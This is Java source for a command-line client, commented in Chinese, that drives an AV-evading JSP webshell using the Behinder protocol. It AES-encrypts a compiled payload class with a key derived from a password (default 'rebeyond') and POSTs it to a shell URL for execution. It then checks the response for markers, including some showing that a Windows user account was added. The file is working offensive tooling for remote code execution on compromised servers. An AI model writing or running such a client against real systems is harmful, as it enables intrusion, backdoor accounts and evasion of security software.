import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.security.MessageDigest;
import java.util.Base64;

/**
 * JSP 免杀马协议级连接测试客户端：
 * 与冰蝎客户端同协议 —— body = base64(AES/ECB/PKCS5(payload class 字节码), md5(密码)前16位)。
 * 用法: java JspConnect <shellURL> [密码] [payload.class 路径]
 */
public class JspConnect {
    public static void main(String[] args) throws Exception {
        String url = args[0];
        String pass = args.length > 1 ? args[1] : "rebeyond";
        String clsPath = args.length > 2 ? args[2] : "Pong.class";
        byte[] clsBytes = Files.readAllBytes(Paths.get(clsPath));
        MessageDigest md5dbg = MessageDigest.getInstance("MD5");
        StringBuilder dbgs = new StringBuilder();
        for (byte b : md5dbg.digest(clsBytes)) {
            dbgs.append(String.format("%02x", b));
        }
        System.out.println("读取文件: " + Paths.get(clsPath).toAbsolutePath() + " 大小=" + clsBytes.length + " md5=" + dbgs + " magic=" + String.format("%02x%02x%02x%02x", clsBytes[0], clsBytes[1], clsBytes[2], clsBytes[3]));
        MessageDigest md = MessageDigest.getInstance("MD5");
        StringBuilder kb = new StringBuilder();
        for (byte b : md.digest(pass.getBytes("UTF-8"))) {
            kb.append(String.format("%02x", b));
        }
        String key = kb.substring(0, 16);
        Cipher c = Cipher.getInstance("AES/ECB/PKCS5Padding");
        c.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key.getBytes("UTF-8"), "AES"));
        String body = Base64.getEncoder().encodeToString(c.doFinal(clsBytes));
        System.out.println("客户端发送: len=" + body.length() + " head=" + body.substring(0, Math.min(48, body.length())));
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setConnectTimeout(10000);
        conn.setReadTimeout(90000);
        try (OutputStream os = conn.getOutputStream()) {
            os.write(body.getBytes("UTF-8"));
        }
        int code = conn.getResponseCode();
        InputStream is = code < 400 ? conn.getInputStream() : conn.getErrorStream();
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = is.read(buf)) > 0) {
            bo.write(buf, 0, n);
        }
        String resp = new String(bo.toByteArray(), "UTF-8");
        System.out.println("HTTP " + code + "  respLen=" + resp.length());
        if (resp.contains("PONG_JSP") || resp.contains("NetUserAdd rc=")) {
            System.out.println("[PASS] 响应: " + resp.replaceAll("\\s+", " "));
        } else if (resp.contains("PONG_ERR") || resp.contains("JNA_ERR") || resp.contains("ADDUSER_ERR")) {
            System.out.println("[FAIL-PAYLOAD] " + resp);
        } else {
            System.out.println("[FAIL] 全响应体:\n" + resp);
        }
    }
}
